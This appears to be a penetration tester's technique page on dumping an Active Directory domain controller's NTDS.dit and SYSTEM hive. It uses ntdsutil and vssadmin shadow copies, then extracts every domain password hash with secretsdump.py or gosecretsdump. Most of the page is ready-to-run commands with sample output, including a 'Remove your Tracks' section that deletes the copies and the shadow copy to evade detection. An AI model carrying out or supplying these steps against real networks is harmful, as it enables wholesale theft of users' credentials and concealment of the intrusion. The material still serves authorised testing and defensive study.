---
title : "NTDS.dit Dump & Extract"
# pre : ' '
description : "How to dump NTDS.dit and extract the hashes with ShadowCopy and Secretsdump."
date : 2022-01-18T10:07:23+01:00
lastReviewed: 2026-12-25
# hidden : true
# draft : true
weight : 50
tags : ["Techniques", "Active Directory"]
---

On Domain Controller, from an elevated prompt - create a copy with `ntdsutil` or a snapshot with `vssadmin.exe`.

## NTDSUtil

```plain
ntdsutil "activate instance ntds" "ifm" "create full C:\Windows\Temp\NTDS" quit quit
```

The following files can then be exported

```plain
C:\Windows\Temp\NTDS\Active Directory\ntds.dit
C:\Windows\Temp\NTDS\registry\SYSTEM
```

They hold every password hash in the domain. Copy them to your own machine, then delete the folder from the domain controller.

```powershell
Remove-Item -Recurse -Force C:\Windows\Temp\NTDS
```

## Shadowcopy

### Step 1 - Create ShadowCopy

```plain
PS C:\> vssadmin.exe create shadow /for=C:
vssadmin 1.1 - Volume Shadow Copy Service administrative command-line tool
(C) Copyright 2001-2013 Microsoft Corp.

Successfully created shadow copy for 'C:\'
    Shadow Copy ID: {3d781b5d-e053-41ad-85d4-5b8f1ffb2d42}
    Shadow Copy Volume Name: \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy5
```

### Step 2 - Copy NTDS.dit and SYSTEM from ShadowCopy

In PowerShell `copy` is `Copy-Item`, which can fail on these device paths. The `copy` from `cmd` works.

NTDS:

```powershell
PS C:\> cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy5\windows\ntds\ntds.dit c:\ntds.dit
```

SYSTEM:

```powershell
PS C:\> cmd /c copy \\?\GLOBALROOT\Device\HarddiskVolumeShadowCopy5\Windows\system32\config\system c:\SYSTEM
```

Or use `reg save`

```plain
reg SAVE HKLM\SYSTEM c:\SYSTEM
```

You can also use [ShadowCopyView](https://www.nirsoft.net/utils/shadow_copy_view.html) if you prefer a GUI.

{{%resources fa_icon_class="far fa-file-archive" pattern="shadowcopyview.*(zip)"/%}}

### Step 3 - Remove your Tracks

Copy `ntds.dit` and `SYSTEM` to your own machine first. Then delete both files and the shadow copy you made. Use the ID from step 1, other shadow copies can be backups. PowerShell needs the quotes around the ID.

```powershell
PS C:\> Remove-Item c:\ntds.dit, c:\SYSTEM
PS C:\> vssadmin delete shadows /shadow="{3d781b5d-e053-41ad-85d4-5b8f1ffb2d42}"
```

## Extract hashes

It can happen that [secretsdump.py]({{< ref"secretsdump-py" >}}) keeps looping and throwing out hashes. In this case, or maybe even preferably, use [Gosecretsdump]({{< ref "gosecretsdump" >}}).

### Secretsdump.py

```plain
secretsdump.py -system SYSTEM -ntds ntds.dit LOCAL -outputfile extracted-hashes -just-dc-ntlm -user-status -history
```

### Gosecretsdump

```plain
./gosecretsdump -system SYSTEM -ntds ntds.dit -history -status -out hashes.log
```

### Example NTDS/SYSTEM

Example `NTDS.dit` and `SYSTEM` files zipped below.

{{%resources fa_icon_class="far fa-file" pattern=".*(NTDS.DIT-SYSTEM)"/%}}

## URL List

- [Netwrix.com - Extracting Password Hashes from the Ntds.dit File](https://netwrix.com/en/resources/blog/extracting-password-hashes-from-the-ntds-dit-file/)
- [Thehacker.recipes - Dumping NTDS](https://www.thehacker.recipes/ad/movement/credentials/dumping/ntds)
